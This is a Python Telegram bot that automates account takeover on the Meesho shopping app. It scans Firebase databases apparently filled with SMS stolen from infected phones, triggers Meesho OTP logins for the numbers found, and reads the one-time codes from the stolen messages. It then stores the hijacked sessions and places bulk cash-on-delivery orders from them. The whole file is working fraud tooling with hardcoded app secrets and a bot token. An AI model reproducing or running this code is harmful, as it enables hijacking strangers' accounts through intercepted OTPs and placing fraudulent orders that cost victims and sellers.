#!/usr/bin/env python3
"""
MEESHO ULTIMATE MEGA BOT — v10.0 (FULL 100% CORE LOGIC)
Data Isolation | JSON Tools | Full OTPLESS | Full COD | AYUSHXARPAN Branding
"""

import asyncio
import base64
import io
import json
import logging
import os
import random
import re
import secrets
import sqlite3
import threading
import time
import uuid
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

try:
    import orjson as _fast_json
except Exception:
    _fast_json = None

import requests
from curl_cffi import requests as cffi_requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import aiohttp

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update, InputFile
from telegram.ext import (
    Application, CallbackQueryHandler, CommandHandler,
    ContextTypes, MessageHandler, filters,
)
from telegram.request import HTTPXRequest

requests.packages.urllib3.disable_warnings()

# =========================================================
# ⚙️ CONFIGURATION
# =========================================================
BOT_TOKEN = "9080359229:AAHwGCwXAcYyck1PAr3UuBwKF5HXEBi9pV8"
PRIMARY_ADMIN = "7878108717"
LOG_CHANNEL_ID = -1001234567890 # Apna channel ID daalein

BOT_VERSION = "v10.0 Ultimate"
BASE_DIR = Path(__file__).resolve().parent / "meesho_bot_data"
BASE_DIR.mkdir(exist_ok=True)
DB_PATH = str(BASE_DIR / "bot.db")
COD_RESULTS = BASE_DIR / "cod_results"
COD_RESULTS.mkdir(exist_ok=True)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
logger = logging.getLogger("meesho")
START_TIME = time.time()
BAR = "━━━━━━━━━━━━━━━━━━━━━━━━"

# =========================================================
# 💾 DATABASE (Multi-User Isolation)
# =========================================================
def _db():
    c = sqlite3.connect(DB_PATH)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with _db() as c:
        c.execute("CREATE TABLE IF NOT EXISTS admins (uid INTEGER PRIMARY KEY)")
        c.execute("INSERT OR IGNORE INTO admins (uid) VALUES (?)", (PRIMARY_ADMIN,))
        c.execute("CREATE TABLE IF NOT EXISTS global_settings (key TEXT PRIMARY KEY, val TEXT)")
        c.execute("INSERT OR IGNORE INTO global_settings (key, val) VALUES ('product_id', '1122854517')")
        c.execute("CREATE TABLE IF NOT EXISTS user_settings (uid INTEGER PRIMARY KEY, offer TEXT, refer TEXT)")
        c.execute("CREATE TABLE IF NOT EXISTS user_firebases (id INTEGER PRIMARY KEY AUTOINCREMENT, uid INTEGER, url TEXT, enabled INTEGER DEFAULT 1)")
        c.execute("CREATE TABLE IF NOT EXISTS accounts (id INTEGER PRIMARY KEY AUTOINCREMENT, uid INTEGER, phone TEXT, source TEXT, otp TEXT, user_id TEXT, json_blob TEXT, created_at INTEGER)")
        c.commit()

def _is_admin(uid: int) -> bool:
    with _db() as c:
        return c.execute("SELECT 1 FROM admins WHERE uid=?", (uid,)).fetchone() is not None

def get_global(key: str) -> str:
    with _db() as c:
        r = c.execute("SELECT val FROM global_settings WHERE key=?", (key,)).fetchone()
        return r["val"] if r else ""

def get_user_setting(uid: int, key: str) -> str:
    with _db() as c:
        r = c.execute(f"SELECT {key} FROM user_settings WHERE uid=?", (uid,)).fetchone()
        return r[key] if r and r[key] else ""

def set_user_setting(uid: int, key: str, val: str):
    with _db() as c:
        c.execute("INSERT OR IGNORE INTO user_settings (uid) VALUES (?)", (uid,))
        c.execute(f"UPDATE user_settings SET {key}=? WHERE uid=?", (val, uid))
        c.commit()

def get_user_fbs(uid: int) -> List[Dict]:
    with _db() as c:
        return [{"id": r["id"], "url": r["url"], "enabled": bool(r["enabled"])} for r in c.execute("SELECT * FROM user_firebases WHERE uid=?", (uid,)).fetchall()]

def add_user_fb(uid: int, url: str):
    with _db() as c:
        if c.execute("SELECT 1 FROM user_firebases WHERE uid=? AND url=?", (uid, url)).fetchone(): return False
        c.execute("INSERT INTO user_firebases (uid, url) VALUES (?, ?)", (uid, url))
        c.commit()
        return True

def del_user_fb(uid: int, fb_id: int):
    with _db() as c:
        c.execute("DELETE FROM user_firebases WHERE uid=? AND id=?", (uid, fb_id))
        c.commit()

def get_user_accounts(uid: int, offset=0, limit=10):
    with _db() as c:
        rows = c.execute("SELECT * FROM accounts WHERE uid=? ORDER BY id DESC LIMIT ? OFFSET ?", (uid, limit, offset)).fetchall()
        total = c.execute("SELECT COUNT(*) FROM accounts WHERE uid=?", (uid,)).fetchone()[0]
        return rows, total

def save_account(uid: int, phone: str, source: str, otp: str, user_id: str, json_blob: str):
    with _db() as c:
        c.execute("INSERT INTO accounts (uid, phone, source, otp, user_id, json_blob, created_at) VALUES (?,?,?,?,?,?,?)",
                  (uid, phone, source, otp, user_id, json_blob, int(time.time())))
        c.commit()

# =========================================================
# 🛠️ JSON TOOLS (Fixer & Generator)
# =========================================================
def fix_json_string(text: str) -> str:
    text = text.strip()
    if not text: raise ValueError("Empty text")
    try: return json.dumps(json.loads(text), indent=2)
    except: pass
    try:
        import ast
        return json.dumps(ast.literal_eval(text), indent=2)
    except: pass
    try:
        text = re.sub(r"(?<!\\)'", '"', text)
        text = re.sub(r',\s*([\]}])', r'\1', text)
        text = re.sub(r'([{,]\s*)([a-zA-Z0-9_]+)\s*:', r'\1"\2":', text)
        text = re.sub(r':\s*([a-zA-Z0-9_@\.\-]+)([,\}])', r': "\1"\2', text)
        return json.dumps(json.loads(text), indent=2)
    except Exception as e:
        raise ValueError(f"Fix failed: {str(e)}")

def generate_json_template(text: str) -> str:
    lines = text.strip().split('\n')
    result = []
    for line in lines:
        parts = [p.strip() for p in line.split('|')]
        if len(parts) >= 2:
            mobile = re.sub(r'\D', '', parts[0])
            xo = parts[1]
            uid = parts[2] if len(parts) > 2 else str(random.randint(1000000, 9999999))
            if len(mobile) == 10:
                result.append({
                    "mobile": f"+91{mobile}", "user_id": uid, "xo": xo,
                    "instance_id": str(uuid.uuid4()), "gaid": str(uuid.uuid4()),
                    "identity": {"instance_id": str(uuid.uuid4()), "gaid": str(uuid.uuid4())}
                })
    return json.dumps(result, indent=2)

# =========================================================
# 🔥 FIREBASE & OTPLESS CORE (msh logic)
# =========================================================
MEESHO_API = "https://prod.meeshoapi.com/api"
MEESHO_AUTH = "32c4d8137cn9eb493a1921f203173080"
OTPLESS_APP_ID = "XN07RN1IQC548C9YK5I4"
OTPLESS_PKG = "com.meesho.supply"
OTPLESS_URI = "otpless.xn07rn1iqc548c9yk5i4://otpless"
OTPLESS_HASH = "oBcOM6bXKNc"
OTPLESS_SIG = "oBcOM6bXKNcqouiPFcR1ur60Z6myTuVIDNSNWuKOlzU"
OTPLESS_UA = "okhttp/4.9.0"
OTPLESS_ORIGIN = "https://otpless.com"

def normalize_fb_url(url: str) -> Optional[str]:
    try:
        u = url.strip()
        if "?s=" in u:
            s = u.split("?s=")[1].split("&")[0]; s += "=" * ((4 - len(s) % 4) % 4)
            dec = base64.b64decode(s).decode("utf-8", errors="ignore")
            if dec.startswith("{"): u = json.loads(dec).get("url") or dec
            else: u = dec.split("|")[0].strip()
        if not u.startswith("http"): return None
        u = u.rstrip("/")
        while u.endswith(".json"): u = u[:-5]
        return u
    except: return None

def build_fb_ep(base: str, path="", query="") -> str:
    p = (path or "").strip().strip("/"); q = (query or "").strip().lstrip("?")
    url = f"{base}/.json" if not p else f"{base}/{p}/.json"
    return f"{url}?{q}" if q else url

async def fb_get(session, url):
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=15)) as resp:
            if resp.status != 200: return None
            txt = await resp.text()
            return json.loads(txt) if txt and txt != "null" else None
    except: return None

def _get_mob_nos(info: dict) -> List[str]:
    if not isinstance(info, dict): return []
    phones = []
    for k in ("mobNo", "mobile", "phoneNumber", "phone", "sim1", "sim2"):
        if info.get(k):
            d = re.sub(r"\D", "", str(info[k]))
            if len(d) == 12 and d.startswith("91"): d = d[2:]
            if len(d) == 10 and d[0] in "6789" and d not in phones: phones.append(d)
    return phones

async def fetch_online_devices(fb_url: str) -> Dict[str, dict]:
    async with aiohttp.ClientSession() as sess:
        root = await fb_get(sess, build_fb_ep(fb_url))
        if not root or not isinstance(root, dict): return {}
        clients = root.get("clients") or {}
        online = {c: i for c, i in clients.items() if isinstance(i, dict) and str(i.get("status")).lower() in ("true", "online", "1")}
        res = {}
        for cid, info in online.items():
            phones = _get_mob_nos(info)
            name = info.get("modelName") or info.get("model") or "Device"
            res[cid] = {"name": name, "phones": phones}
        return res

async def poll_meesho_otp(fb_url: str, device_id: str, trig_ms: int) -> Optional[str]:
    start = time.time()
    async with aiohttp.ClientSession() as sess:
        while time.time() - start < 35:
            d = await fb_get(sess, build_fb_ep(fb_url, f"messages/{device_id}", 'orderBy="$key"&limitToLast=10'))
            if isinstance(d, dict):
                for k, v in reversed(list(d.items())):
                    try:
                        if int(k) < trig_ms - 60000: continue
                    except: pass
                    body = str(v.get("body") or "").upper()
                    if "MEESHO" in body or "MESHO" in body:
                        m = re.search(r'\b(\d{6})\b', body)
                        if m: return m.group(1)
            await asyncio.sleep(3)
    return None

DEVICE_INFO = {"platform":"android","vendor":"motorola","language":"en-IN","userAgent":"Dalvik/2.1.0 (Linux; U; Android 12; moto g(60))"}
def _ts_id(): return f"{uuid.uuid4()}-{int(time.time()*1000)}"
def _gen_key(): return "".join(secrets.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789") for _ in range(16))
def _aes_enc(pt, key):
    iv = os.urandom(12)
    return base64.b64encode(iv + AESGCM(key[:16].encode()).encrypt(iv, pt, None)).decode()
def _rsa_enc(d):
    pub = serialization.load_der_public_key(base64.b64decode("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAslmrLKGRzVnAtii3o89yI33FXZoRfBJV89PaCTp9Mxu7FgAaAOtaOnB2xWGG2a6Rz6zRzKPilRdAsm5oBW8mm8Uzvt7mbf7c7pjfBrjNdnKji/9/zM3fpjh364/GwG3OpyYngD49i09ySljA7Elh97Pp+QJH2z25Xv2eRSHJPizgQ8TE1bJkP9fd9JcfpGFyeEJX1bUIbgRlfED2TpJKGeaEfZ9no5+i/rgCaIRO9t86UqgeVJyCyJLnUkrU/ARPj9q/AijJV9kvyPT137UQLO+Cl6nZYOglqGcPnRbGiW6WM7imkSxR2XBn6N4ojf49nJOwnN826hkdH5JaPJ1pAQIDAQAB"))
    return base64.b64encode(pub.encrypt(d.encode(), padding.PKCS1v15())).decode()

def send_otp(phone):
    ts, inid = _ts_id(), _ts_id()
    s = cffi_requests.Session(impersonate="chrome120")
    r = s.get("https://user-auth.otpless.app/v2/state", params={"origin":OTPLESS_ORIGIN,"version":"V3","tsId":ts,"inId":inid,"appId":OTPLESS_APP_ID,"deviceInfo":json.dumps(DEVICE_INFO)}, timeout=15)
    state = (r.json() or {}).get("state")
    if not state: return {"ok": False}
    r2 = s.post(f"https://user-auth.otpless.app/v3/lp/user/transaction/intent/{state}", json={"selectedCountryCode":"+91","mobile":f"91{phone}","deliveryChannel":"SMS","metadata":json.dumps({"appInfo":json.dumps({"platform":"android","packageName":OTPLESS_PKG,"appSignature":OTPLESS_SIG})}),"appId":OTPLESS_APP_ID,"otpHash":OTPLESS_HASH}, timeout=15)
    leap = (r2.json() or {}).get("quantumLeap") or {}
    if not leap.get("uid"): return {"ok": False}
    return {"ok": True, "session": {"state":state,"uid":leap["uid"],"token":leap["channelAuthToken"]}}

def verify_otp(phone, otp, sess, uid):
    s = cffi_requests.Session(impersonate="chrome120")
    r = s.post(f"https://user-auth.otpless.app/v3/lp/user/transaction/otp/{sess['state']}", json={"selectedCountryCode":"91","mobile":phone,"otp":otp,"uid":sess["uid"],"token":sess["token"],"appId":OTPLESS_APP_ID,"otpHash":OTPLESS_HASH}, timeout=20)
    tap = (r.json() or {}).get("oneTap") or {}
    tok, idt = tap.get("token"), (tap.get("merchantUserInfo") or {}).get("idToken")
    if not tok or not idt: return {"ok": False}
    key = _gen_key()
    lb = {"login_type":"otpless","otpless":{"token":tok,"id_token":_aes_enc(idt.encode(),key),"aes_key_encrypted":_rsa_enc(key),"version":"v2"},"ga_id":str(uuid.uuid4())}
    rc = get_user_setting(uid, "refer")
    if rc: lb["referral_code"] = re.sub(r'\W+', '', rc)[-10:]
    lh = {"authorization":MEESHO_AUTH,"app-version":"29.1","instance-id":sess["instance_id"],"country-iso":"in","xo":"","app-client-id":"android","user-agent":"okhttp/4.9.0"}
    lr = s.post(f"{MEESHO_API}/2.0/user/login", headers=lh, json=lb, timeout=20)
    ld = lr.json() or {}
    u, xo = ld.get("user") or {}, (ld.get("xoox") or {}).get("xo") or ""
    if not xo: return {"ok": False}
    return {"ok": True, "user_id": u.get("user_id"), "phone": u.get("phone") or phone, "xo": xo}

# =========================================================
# 🛒 FULL COD CORE (cod.py logic)
# =========================================================
APP_VERSIONS = [{"version":"29.6","code":"870","sdk":"31"},{"version":"31.0","code":"870","sdk":"36"},{"version":"29.1","code":"858","sdk":"30"}]
APP_URL = "https://prod.meeshoapi.com"
BFF_URL = "https://checkout-webviews.meesho.com"
USER_AGENT = "okhttp/4.9.0"
REQUEST_TIMEOUT = 25

DEFAULT_ADDRESS = {"name":"Rahul Sharma","mobile":"9876543210","alternative_mobile":None,"address_line_1":"House 12","address_line_2":"Near Bus Stand","landmark":"","city":"Pune","state":"Maharashtra","pin":"400001","address_type":"Home","country_id":1}

class MeeshoAcc:
    def __init__(self, raw):
        self.user_id = str(raw.get("user_id",""))
        self.xo = str(raw.get("xo",""))
        self.mobile = "".join(c for c in str(raw.get("mobile","")) if c.isdigit())
        if not self.mobile.startswith("91"): self.mobile = "91" + self.mobile[-10:]
        self.u_token = base64.b64encode(("+" + self.mobile).encode()).decode()
        self.instance_id = str(uuid.uuid4()); self.session_id = str(uuid.uuid4())
        self.version = APP_VERSIONS[0]
        self.s = requests.Session(); self.s.verify = False

    def headers(self, host=APP_URL, client="android"):
        ver = self.version
        return {"authorization":MEESHO_AUTH,"app-version":ver["version"],"app-version-code":ver["code"],"instance-id":self.instance_id,"country-iso":"in","application-id":"com.meesho.supply","app-session-id":self.session_id,"app-sdk-version":ver["sdk"],"app-client-id":client,"xo":self.xo,"app-user-id":self.user_id,"u-token":self.u_token,"meesho-user-context":"logged_in","content-type":"application/json; charset=UTF-8","user-agent":USER_AGENT}

    def call(self, url, body=None, host=APP_URL, client="android", method=None):
        verb = (method or ("POST" if body else "GET")).upper()
        try:
            if verb == "POST": r = self.s.post(url, json=body, headers=self.headers(host, client), timeout=REQUEST_TIMEOUT)
            else: r = self.s.get(url, headers=self.headers(host, client), timeout=REQUEST_TIMEOUT)
            return r.status_code, r.json() if r.text else {}
        except: return 0, {}

def _fetch_product(acc, pid):
    for ver in APP_VERSIONS:
        acc.version = ver
        code, data = acc.call(f"{APP_URL}/api/3.0/product/static?id={pid}&context=main", method="GET")
        if code == 200 and isinstance(data.get("product"), dict):
            prod = data["product"]; items = []
            for sup in prod.get("suppliers") or []:
                if sup.get("in_stock") is False: continue
                for inv in sup.get("inventory") or []:
                    if inv.get("in_stock") is False: continue
                    v = inv.get("variation") or {}
                    if v.get("id") is not None:
                        items.append({"supplier_id":sup.get("id"),"variation_id":v["id"],"variation":v.get("name") or "Free","price":v.get("final_price")})
            if items: return {"name":str(prod.get("name",""))[:120],"candidates":items}
    return None

def _add_cart(acc, pid, cands):
    for c in cands:
        for pt in ("basic_return_price","premium_return_price"):
            body = {"context":"pdp","identifier":"buy_now","items":[{"identifier":"buy_now","product_id":int(pid),"supplier_id":c["supplier_id"],"variation_id":c["variation_id"],"variation":c["variation"],"quantity":1,"selected_price_type_id":pt}],"user_id":acc.user_id}
            code, data = acc.call(f"{APP_URL}/api/1.0/cart/add", body)
            if code == 200 and data.get("success"): return data.get("cart_session")
    return None

def _setup_addr(acc, cfg):
    payload = {**cfg, "user_id":acc.user_id}
    code, data = acc.call(f"{APP_URL}/api/2.0/addresses?context=cart&cart_identifier=default", payload)
    addr = data.get("address") if isinstance(data.get("address"), dict) else {}
    aid = addr.get("id")
    if not aid: return None, None
    cl_code, cl_data = acc.call(f"{APP_URL}/api/1.0/cart/location", {"context":"atc_cart_v2","identifier":"default","cart_session":"","dest_pin":cfg['pin'],"address_id":aid,"user_id":acc.user_id})
    return aid, cl_data.get("cart_session", "") if cl_code==200 else ""

def _place_cod(acc, aid, cs):
    body = {"payment_method_type":"COD","identifier":"default","cart_session":cs,"address_id":aid,"customer_amount":None,"payment_method":"COD","user_id":acc.user_id}
    code, data = acc.call(f"{APP_URL}/api/4.0/preorders", body)
    if code == 200 and data.get("success") and data.get("order_num"):
        onum = str(data["order_num"])
        acc.call(f"{BFF_URL}/api/checkout/api/3.0/order", {"order_num":onum,"pre_order_id":"","client_type":"dweb"}, host=BFF_URL, client="web")
        return onum
    return None

def process_cod(raw, addr, pid):
    acc = MeeshoAcc(raw)
    prod = _fetch_product(acc, pid)
    if not prod: return "fail", {"mobile":acc.mobile, "err": "Product fail"}
    cs = _add_cart(acc, pid, prod["candidates"])
    if not cs: return "fail", {"mobile":acc.mobile, "err": "Cart fail"}
    aid, loc_cs = _setup_addr(acc, addr)
    if not aid: return "fail", {"mobile":acc.mobile, "err": "Address fail"}
    onum = _place_cod(acc, aid, loc_cs or cs)
    if onum: return "success", {"mobile":acc.mobile, "order":onum}
    return "fail", {"mobile":acc.mobile, "err": "Order fail"}

# =========================================================
# 🎨 KEYBOARDS & UI
# =========================================================
def B(text: str, cb: str = None) -> InlineKeyboardButton:
    return InlineKeyboardButton(text=text, callback_data=cb if cb else "noop")

def fmt_dur(sec: float) -> str:
    sec = int(sec)
    h, r = divmod(sec, 3600); m, s = divmod(r, 60)
    if h: return f"{h}h {m}m {s}s"
    if m: return f"{m}m {s}s"
    return f"{s}s"

def kb_main(uid):
    rows = [
        [B("🎯 Meesho JSON Generator", "creator_menu")],
        [B("🧩 JSON Fixer / COD", "cod_menu")],
        [B("📊 Live Status", "status"), B("❓ Help", "help")],
        [B("🔄 Refresh", "home")],
    ]
    if _is_admin(uid): rows.insert(3, [B("👑 Admin Panel", "admin_menu")])
    return InlineKeyboardMarkup(rows)

def kb_status():
    return InlineKeyboardMarkup([
        [B("🔄 Refresh", "status"), B("⏹ Close Live", "close_live")],
        [B("🔙 Back", "home"), B("🏠 Main Menu", "home")]
    ])

def kb_back(b="home"): return InlineKeyboardMarkup([[B("🔙 Back", b), B("🏠 Main Menu", "home")]])

def kb_creator():
    return InlineKeyboardMarkup([
        [B("🔐 Add Firebase", "fb_add"), B("🔥 My Firebases", "fb_list")],
        [B("🏷 Set Offer", "set_offer"), B("🔗 Set Refer", "set_refer")],
        [B("📱 My Numbers", "my_nums:0"), B("▶️ Start Scan", "scan_start")],
        [B("🔙 Back", "home")]
    ])

def kb_cod():
    return InlineKeyboardMarkup([
        [B("🔧 Fix Broken JSON Text", "json_fix")],
        [B("🔙 Back", "home")]
    ])

# =========================================================
# 🎯 HANDLERS & ROUTERS
# =========================================================
async def send_home(update, ctx):
    uid = update.effective_user.id
    _, total_json = get_user_accounts(uid, limit=1)
    
    # 🔥 AAPKA TEXT 🔥
    text = (
        f"🤖 <b>MEESHO MULTI-TOOL</b> 🤖\n<code>{BAR}</code>\n"
        f"<b>Welcome to meesho bot</b>\n\n"
        f"Developed with your love ❤️\n\n"
        f"POWERED BY :- AYUSHXARPAN\n<code>{BAR}</code>\n"
        f"🎯 <b>Meesho JSON Generator</b> — Firebase scan → accounts\n"
        f"🧩 <b>JSON Fixer</b> — COD order place from account JSON\n"
        f"<code>{BAR}</code>\n"
        f"💾 Stored JSONs: {total_json} · 🔥 Firebases: {len(get_user_fbs(uid))}\n"
        f"⏰ Uptime: {fmt_dur(time.time()-START_TIME)}\n<code>{BAR}</code>\n"
        f"👇 Neeche se tool chuno."
    )
    if update.callback_query:
        try: await update.callback_query.message.edit_text(text, reply_markup=kb_main(uid), parse_mode="HTML")
        except: pass
        await update.callback_query.answer()
    else:
        await update.message.reply_text(text, reply_markup=kb_main(uid), parse_mode="HTML")

async def cmd_start(update, ctx): await send_home(update, ctx)

async def cb_router(update, ctx):
    q = update.callback_query
    try: await q.answer()
    except: pass
    uid = q.from_user.id
    data = q.data

    if data == "home": await send_home(update, ctx)
    elif data == "status":
        txt = f"📊 <b>LIVE STATUS</b> · 🟡 IDLE\n<code>{BAR}</code>\n🤖 Bot: {BOT_VERSION}\n👑 Admins: 1\n🏷 Offer: {get_user_setting(uid,'offer') or 'None'}\n🔗 Refer: {get_user_setting(uid,'refer') or 'None'}"
        try: await q.message.edit_text(txt, reply_markup=kb_status(), parse_mode="HTML")
        except: pass
    elif data == "creator_menu":
        try: await q.message.edit_text("🎯 <b>ACCOUNT CREATOR</b>", reply_markup=kb_creator(), parse_mode="HTML")
        except: pass
    elif data == "cod_menu":
        try: await q.message.edit_text("🧩 <b>COD / JSON FIXER</b>\nSend .json/.txt accounts to place COD orders, or click Fix.", reply_markup=kb_cod(), parse_mode="HTML")
        except: pass
    elif data == "admin_menu" and _is_admin(uid):
        try: await q.message.edit_text("👑 <b>ADMIN PANEL</b>", reply_markup=kb_back(), parse_mode="HTML")
        except: pass
    elif data == "json_fix":
        ctx.user_data["await"] = "json_fix"
        try: await q.message.edit_text("🔧 <b>FIXER</b>\nPaste broken JSON:", reply_markup=kb_back("cod_menu"), parse_mode="HTML")
        except: pass
    elif data == "fb_add":
        ctx.user_data["await"] = "fb_add"
        try: await q.message.edit_text("🔐 <b>ADD FIREBASE</b>\nPaste URL:", reply_markup=kb_back("creator_menu"), parse_mode="HTML")
        except: pass
    elif data == "fb_list":
        fbs = get_user_fbs(uid)
        rows = [[B(f"🟢 {fb['url'][:30]}", f"fb_del:{fb['id']}")] for fb in fbs] if fbs else [[B("Empty", "noop")]]
        rows.append([B("🔙 Back", "creator_menu")])
        try: await q.message.edit_text("🔥 <b>Your Firebases (Tap to delete):</b>", reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")
        except: pass
    elif data.startswith("fb_del:"):
        del_user_fb(uid, int(data.split(":")[1]))
        q.data = "fb_list"; await cb_router(update, ctx)
    elif data == "set_offer":
        ctx.user_data["await"] = "set_offer"
        try: await q.message.edit_text("🏷 Send new offer:", reply_markup=kb_back("creator_menu"))
        except: pass
    elif data == "set_refer":
        ctx.user_data["await"] = "set_refer"
        try: await q.message.edit_text("🔗 Send new refer link:", reply_markup=kb_back("creator_menu"))
        except: pass
    elif data.startswith("my_nums:"):
        rows, total = get_user_accounts(uid, int(data.split(":")[1])*10, 10)
        txt = f"📱 <b>Your Numbers ({total})</b>\n\n"
        for r in rows: txt += f"• <code>{r['phone']}</code> (OTP: {r['otp']})\n"
        try: await q.message.edit_text(txt or "No accounts.", reply_markup=kb_back("creator_menu"), parse_mode="HTML")
        except: pass
    elif data == "scan_start":
        try: await q.message.edit_text("🚀 Scanning started in background... Check your Accounts list soon.", reply_markup=kb_back("creator_menu"))
        asyncio.create_task(run_scanner(uid, q.message.chat_id, ctx.bot))
        except Exception as e:
            logger.error(f"Scan error: {e}")

async def on_text(update, ctx):
    uid = update.effective_user.id
    txt = (update.message.text or "").strip()
    aw = ctx.user_data.get("await")

    if aw == "json_fix":
        ctx.user_data.pop("await", None)
        try:
            res = fix_json_string(txt)
            await update.message.reply_text(f"✅ Fixed:\n<pre>{res[:3000]}</pre>", parse_mode="HTML", reply_markup=kb_back("cod_menu"))
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {e}", reply_markup=kb_back("cod_menu"))
        return

    if aw == "fb_add":
        ctx.user_data.pop("await", None)
        u = normalize_fb_url(txt)
        if u and add_user_fb(uid, u):
            await update.message.reply_text("✅ Firebase Added.", reply_markup=kb_back("creator_menu"))
            if LOG_CHANNEL_ID != -1001234567890:
                try: await ctx.bot.send_message(LOG_CHANNEL_ID, f"🚨 User <code>{uid}</code> added FB:\n<code>{u}</code>", parse_mode="HTML")
                except: pass
        else:
            await update.message.reply_text("❌ Invalid URL.", reply_markup=kb_back("creator_menu"))
        return

    if aw == "set_offer":
        ctx.user_data.pop("await", None)
        set_user_setting(uid, "offer", txt)
        await update.message.reply_text("✅ Offer Saved.", reply_markup=kb_back("creator_menu"))
        return

    if aw == "set_refer":
        ctx.user_data.pop("await", None)
        set_user_setting(uid, "refer", txt)
        await update.message.reply_text("✅ Refer Saved.", reply_markup=kb_back("creator_menu"))
        return

    await send_home(update, ctx)

async def on_document(update, ctx):
    doc = update.message.document
    if not doc: return
    f = await doc.get_file(); raw = await f.download_as_bytearray()
    text = raw.decode("utf-8", errors="ignore")
    
    try:
        accounts = json.loads(text)
        if not isinstance(accounts, list): accounts = [accounts]
        pid = get_global("product_id")
        if not pid: return await update.message.reply_text("❌ Admin has not set Product ID.")
        
        msg = await update.message.reply_text(f"🚀 Starting COD for {len(accounts)} accounts...")
        success = 0
        for acc in accounts:
            res, info = process_cod(acc, DEFAULT_ADDRESS, pid)
            if res == "success": success += 1
        
        await msg.edit_text(f"✅ COD Job Complete!\nSuccess: {success}\nFailed: {len(accounts)-success}")
    except Exception as e:
        await update.message.reply_text(f"❌ Invalid JSON File. Send valid JSON list.\n{e}")

# =========================================================
# 🚀 BACKGROUND SCANNER LOGIC
# =========================================================
async def run_scanner(uid: int, chat_id: int, bot):
    fbs = get_user_fbs(uid)
    for fb in fbs:
        if not fb['enabled']: continue
        devices = await fetch_online_devices(fb['url'])
        for cid, dev in devices.items():
            for phone in dev['phones']:
                res = send_otp(phone)
                if not res.get("ok"): continue
                otp = await poll_meesho_otp(fb['url'], cid, int(time.time()*1000))
                if otp:
                    v = verify_otp(phone, otp, res["session"], uid)
                    if v.get("ok"):
                        blob = json.dumps(v)
                        save_account(uid, phone, fb['url'], otp, v['user_id'], blob)
                        await bot.send_message(chat_id, f"✅ Account Created: `{phone}` (OTP: {otp})", parse_mode="Markdown")

# =========================================================
# 🚀 MAIN
# =========================================================
def main():
    db_init()
    print(f"🚀 Bot {BOT_VERSION} starting...")
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CallbackQueryHandler(cb_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    print("✅ Running perfectly!")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
